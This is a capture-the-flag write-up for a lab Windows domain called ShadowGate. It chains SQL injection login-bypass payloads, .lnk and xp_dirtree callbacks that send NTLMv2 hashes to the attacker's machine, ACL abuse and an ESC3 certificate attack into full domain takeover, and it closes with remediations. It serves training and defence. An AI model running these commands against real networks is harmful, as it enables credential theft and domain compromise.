+++
date = '2026-12-21T19:36:16+03:00'
draft = false
title = 'ShadowGate 2 — HackSmarter'
tags = ["HackSmarter", "Windows", "Medium", "Active Directory", "SQL Injection", "LLMNR Poisoning", "Responder", "NTLMv2", "BloodHound", "ACL Abuse", "MSSQL", "AD CS", "ESC3", "ESC7", "Certipy", "Impacket", "WinRM", "Privilege Escalation", "CTF Writeup"]
feature = 'feature.png'
showTableOfContents = true
+++

## Overview

ShadowGate provides cybersecurity solutions for global enterprises and is in the process of getting SOC 2 certified. Hack Smarter hired me to perform an internal network penetration test with nothing but VPN access to the network. I mapped the domain controller at `10.1.159.115`, discovered a developer subdomain with a SQL-injectable login portal, bypassed authentication as `mitch.r`, and used a malicious `.lnk` file plus **Responder** to capture and crack his NTLMv2 hash. From there I chained Active Directory ACL abuse through `milo.w` and `svc_mssql`, used MSSQL `xp_dirtree` to capture `bogdan.r`'s hash, took over `oscar.m`, restored a deleted enrollment agent account, and finished with an ESC3 AD CS attack to impersonate `Administrator` and take over the domain.

## Step 1: Reconnaissance and Enumeration

I began with a full port scan against the target `10.1.159.115` to identify running services and potential entry points.

```
nmap -sV -sC -p- 10.1.159.115
```

```
PORT     STATE SERVICE       REASON          VERSION
53/tcp   open  domain        syn-ack ttl 126 Simple DNS Plus
80/tcp   open  http          syn-ack ttl 126 Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
|_http-title: ShadowGate | Advanced Cyber Security Solutions
| http-methods:
|   Supported Methods: OPTIONS TRACE GET HEAD POST
|_  Potentially risky methods: TRACE
88/tcp   open  kerberos-sec  syn-ack ttl 126 Microsoft Windows Kerberos
135/tcp  open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
139/tcp  open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
389/tcp  open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: shadowgate.local, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=SG-DC01.shadowgate.local
| Issuer: commonName=Shadowgate-CA/domainComponent=shadowgate
445/tcp  open  microsoft-ds? syn-ack ttl 126
464/tcp  open  kpasswd5?     syn-ack ttl 126
593/tcp  open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
1433/tcp open  ms-sql-s      syn-ack ttl 126 Microsoft SQL Server 2019 15.00.2000.00; RTM
| ms-sql-ntlm-info:
|   Target_Name: SHADOWGATE
|   NetBIOS_Computer_Name: SG-DC01
|   DNS_Domain_Name: shadowgate.local
3268/tcp open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: shadowgate.local)
3269/tcp open  ssl/ldap      syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: shadowgate.local)
3389/tcp open  ms-wbt-server syn-ack ttl 126 Microsoft Terminal Services
5985/tcp open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
```

**Key Findings:**

- The host is the domain controller `SG-DC01.shadowgate.local` in the `shadowgate.local` domain, running Windows Server 2019.
- Standard Active Directory ports were open: DNS (53), Kerberos (88), RPC (135), SMB (139/445), LDAP (389/3268/3269), and WinRM (5985).
- IIS on port 80 served the corporate website, and Microsoft SQL Server 2019 was exposed on port 1433.
- The TLS certificate for LDAP and RDP was issued by `Shadowgate-CA`, hinting at an internal PKI.

### SMB Enumeration

I first checked whether SMB access was possible without credentials. Listing shares was denied, so I needed a valid domain account.

```
nxc smb 10.1.159.115 -u '' -p ''
nxc smb 10.1.159.115 -u '' -p '' --shares
```

![](smb-null-session.png)

I also tried the common `anonymous` and `guest` accounts, but neither yielded share access.

```
nxc smb 10.1.159.115 -u anonymous -p '' --shares
nxc smb 10.1.159.115 -u guest -p guest --shares
```

![](smb-anon-guest.png)

### Web Enumeration

The IIS site on port 80 showed the ShadowGate landing page. Its team section exposed employee names and roles, which gave me a candidate username list.

![](web-landing-page.png)

![](web-employee-list.png)

I found two job postings. The certificate enrollment role hinted at a PKI-related attack path, and the "apply now" button opened a mail client addressed to `careers@shadowgate.local` with a document attachment — a possible phishing vector. I attempted that route a few times without success and moved on.

![](web-certificate-application.png)

![](web-application-attachment.png)

![](web-pentester-vacancy.png)

Next I fuzzed for virtual hosts, which revealed a `dev` subdomain.

```
ffuf -u http://10.1.159.115 -H "Host: FUZZ.shadowgate.local" -w /usr/share/wordlists/dirb/common.txt -ac -c
```

![](ffuf-dev-subdomain.png)

The `dev.shadowgate.local` portal documented its file upload workflow: developer uploads are moved to a `dev$` network share and reviewed by `mitch.r`. This gave me both a username in the domain's `first.last` naming format and a hint that the upload mechanism ran in a privileged user's context.

![](dev-portal.png)

## Step 2: Initial Access

The developer portal had a login form. I tested a single quote in the username field and got a SQL error, confirming the login was injectable in both the username and password fields.

![](sqli-error.png)

An integer-based payload failed, but a classic string-based tautology worked.

```
1=1--
'1'='1'--
```

![](sqli-integer-fail.png)

![](sqli-boolean-test.png)

I bypassed authentication with either of the following payloads in the username field and any value in the password field.

```
'or 1=1--
mitch.r --
```

This granted me access to the portal as `mitch.r`.

![](sqli-portal-access.png)

To turn this into a domain foothold, I crafted a `.lnk` file pointing back to my machine and uploaded it through the portal, expecting the file-processing workflow to trigger an SMB authentication attempt.

```
python3 ntlm_theft.py -g lnk -s <my-ip> -f ~/hsm/shadowgate2/shadow
```

![](ntlm-theft-lnk.png)

I started **Responder** on my VPN interface to capture the incoming hash.

```
sudo responder -I tun0
```

Responder captured an NTLMv2 hash for `mitch.r`, which I cracked offline with **John the Ripper** to recover his password.

```
john mitch-hash --wordlist=/usr/share/wordlists/rockyou.txt
```

![](responder-mitch-hash.png)

I confirmed the credentials against SMB and listed the available shares.

```
nxc smb shadowgate.local -u mitch.r -p '<REDACTED>' --shares
```

![](smb-mitch-shares.png)

The `dev$` share was empty at the time of access, but the write access via the web upload was already established.

![](dev-share-empty.png)

## Step 3: Domain Enumeration and ACL Abuse

With valid credentials, I collected the domain relationships for **BloodHound** with **BloodyAD**.

```
bloodyad --host 10.1.159.115 -d shadowgate.local -u mitch.r -p '<REDACTED>' get bloodhound
```

![](bloodhound-collection.png)

`mitch.r` had outbound object control over two users, giving me the ability to force a password change on both. `ryan.j` had no special group memberships and no useful outbound control, so I followed the other path.

![](bloodhound-mitch-control.png)

![](bloodhound-ryan.png)

`milo.w` had outbound object control over the `svc_mssql` account, making him the more valuable target. I reset his password with **BloodyAD**.

```
bloodyad --host 10.1.159.115 -d shadowgate.local -u mitch.r -p '<REDACTED>' set password milo.w '<REDACTED>'
```

![](bloodhound-milo-w.png)

![](reset-milo-password.png)

I verified the new credentials worked.

```
nxc smb shadowgate.local -u milo.w -p '<REDACTED>'
```

![](milo-creds-valid.png)

BloodHound showed `milo.w` could modify the owner of `svc_mssql`. I read the current owner, changed it to `milo.w`, and confirmed the change using Impacket's `owneredit`.

```
impacket-owneredit -action read -target 'svc_mssql' 'shadowgate.local'/'milo.w':'<REDACTED>'
impacket-owneredit -action write -new-owner 'milo.w' -target 'svc_mssql' 'shadowgate.local'/'milo.w':'<REDACTED>'
```

![](owneredit-read.png)

![](owneredit-write.png)

![](owner-confirmed.png)

As the owner, I granted my controlled account full control over `svc_mssql` and then reset its password.

```
bloodyad --host 10.1.159.115 -d shadowgate.local -u milo.w -p '<REDACTED>' add genericall SVC_MSSQL milo.w
bloodyad --host 10.1.159.115 -d shadowgate.local -u milo.w -p '<REDACTED>' set password svc_mssql '<REDACTED>'
```

![](genericall-granted.png)

![](reset-svc-mssql.png)

## Step 4: MSSQL Access and Credential Capture

I authenticated to the exposed SQL Server instance as `svc_mssql` using **Impacket**.

```
impacket-mssqlclient 'shadowgate.local'/'svc_mssql':'<REDACTED>'@10.1.159.115 -windows-auth
```

![](mssql-login.png)

I enumerated the databases and tried to use the `ShadowGate` database, but my account lacked permission.

```
SELECT name FROM sys.databases;
USE ShadowGate;
EXEC sp_helprotect;
```

![](mssql-databases.png)

![](mssql-permission-denied.png)

![](mssql-permissions.png)

Since the account could read local directories, I used `xp_dirtree` to list `C:\` and then forced an outbound SMB callback to my machine.

```
EXEC master..xp_dirtree 'C:\', 1, 1;
EXEC xp_dirtree '\\<my-ip>\share';
```

![](mssql-dirtree-c.png)

![](mssql-dirtree-output.png)

**Responder** captured the NTLMv2 hash of `bogdan.r`, and **John the Ripper** cracked it.

```
john bogdan-hash --wordlist=/usr/share/wordlists/rockyou.txt
```

![](responder-bogdan-hash.png)

I verified the credentials against SMB.

```
nxc smb shadowgate.local -u bogdan.r -p '<REDACTED>'
```

![](bogdan-creds-valid.png)

## Step 5: WinRM Access and Account Restoration

BloodHound showed `bogdan.r` was in the Remote Management group and had **GenericAll** over `oscar.m`. I checked `oscar.m` for other useful privileges and found no special group memberships worth noting, but his remote access made him a valuable target, so I reset his password.

```
bloodyad --host 10.1.159.115 -d shadowgate.local -u bogdan.r -p '<REDACTED>' set password oscar.m '<REDACTED>'
```

![](bloodhound-bogdan-group.png)

![](bloodhound-bogdan-genericall.png)

![](bloodhound-oscar.png)

![](reset-oscar-password.png)

Authentication initially failed with `STATUS_INVALID_LOGON_HOURS`. I checked the `logonHours` attribute and found it restricted, so I removed the restriction with `net user` and then authenticated successfully.

```
bloodyad --host 10.1.159.115 -d shadowgate.local -u bogdan.r -p '<REDACTED>' get object oscar.m --attr logonHours --raw
net user oscar.m /times:all
```

![](oscar-logon-hours-error.png)

![](oscar-logonhours-empty.png)

![](oscar-logon-hours-removed.png)

![](oscar-creds-valid.png)

I opened an **Evil-WinRM** session as `oscar.m`.

```
evil-winrm -i shadowgate.local -u oscar.m -p '<REDACTED>'
```

![](winrm-oscar.png)

While enumerating the file system, I found a `mails` folder that `oscar.m` could read. Inside was the termination email for `sam.h`, which revealed a misconfiguration in the certificate enrollment setup. Because `oscar.m` belonged to the IT-SUPPORT group, I could restore the deleted account.

![](oscar-mails-folder.png)

![](sam-termination-email.png)

I restored `sam.h` with **BloodyAD** and reset his password.

```
bloodyad --host 10.1.159.115 -d shadowgate.local -u oscar.m -p '<REDACTED>' set restore 'sam.h'
bloodyad --host 10.1.159.115 -d shadowgate.local -u oscar.m -p '<REDACTED>' set password sam.h '<REDACTED>'
```

![](restore-sam-account.png)

![](reset-sam-password.png)

![](sam-creds-valid.png)

## Step 6: AD CS Exploitation and Domain Compromise

The LDAPS port was not reachable directly, so I forced **Certipy** to use plain LDAP while enumerating certificate templates as `sam.h`.

```
certipy-ad find -u sam.h -p '<REDACTED>' -dc-ip 10.1.159.115 -target SG-DC01.shadowgate.local -vulnerable -ldap-scheme ldap
```

The CA was vulnerable to both **ESC3** and **ESC7**.

![](adcs-ecs3.png)

![](adcs-ecs7.png)

I requested an enrollment agent certificate for `sam.h` using the `Shadowgate-EnrollmentAgent` template, then used it to request a certificate on behalf of `SHADOWGATE\Administrator`.

```
certipy-ad req -u sam.h -p '<REDACTED>' -dc-ip 10.1.159.115 -target SG-DC01.shadowgate.local -ca Shadowgate-CA -template 'Shadowgate-EnrollmentAgent'
certipy-ad req -u sam.h -p '<REDACTED>' -dc-ip 10.1.159.115 -target SG-DC01.shadowgate.local -ca Shadowgate-CA -pfx sam.h.pfx -on-behalf-of 'SHADOWGATE\Administrator'
```

![](certipy-request-sam-pfx.png)

![](certipy-admin-pfx.png)

I authenticated with the resulting administrator certificate to recover the Domain Administrator's NTLM hash.

```
certipy-ad auth -pfx administrator.pfx -dc-ip 10.1.159.115
```

![](certipy-auth-admin.png)

Finally, I used the hash to open an administrative **Evil-WinRM** session and captured the root flag.

```
evil-winrm -i 10.1.159.115 -u Administrator -H '<REDACTED>'
```

![](winrm-admin.png)

![](root-flag.png)

## Conclusion

I compromised the `shadowgate.local` domain starting from VPN-only access by chaining web, identity, and PKI misconfigurations:

1. Virtual host discovery exposed a developer portal with an injectable login.
2. SQL injection bypassed authentication and granted access as `mitch.r`.
3. A malicious `.lnk` file and **Responder** captured and cracked `mitch.r`'s NTLMv2 hash.
4. BloodHound revealed object-control paths that I abused to take over `svc_mssql` via `milo.w`.
5. MSSQL `xp_dirtree` forced a callback that captured and cracked `bogdan.r`'s hash.
6. **GenericAll** abuse gave me WinRM access through `oscar.m` after bypassing logon-hour restrictions.
7. I restored the deleted enrollment agent `sam.h` and exploited ESC3 to impersonate `Administrator`.

To secure the environment, I recommend the following remediations:

- **Fix the login portal:** use parameterized queries and enforce authentication on developer portals.
- **Harden ADCS:** restrict enrollment agent templates, require manager approval, and audit certificate issuance for on-behalf-of requests.
- **Audit ACLs:** remove excessive `ForceChangePassword`, `WriteOwner`, `GenericAll`, and other object-control privileges from standard accounts.
- **Protect against hash capture:** enable SMB signing and disable NTLM where possible; restrict outbound SMB from servers.
- **Least privilege for service accounts:** remove interactive logon rights and directory-reading procedures such as `xp_dirtree` from SQL service accounts.
- **Monitor account changes:** alert on password resets, ownership changes, logon-hours modifications, and restores of deleted objects.
- **Enforce strong credentials:** use long, unique passwords to resist offline cracking of captured NTLMv2 hashes.
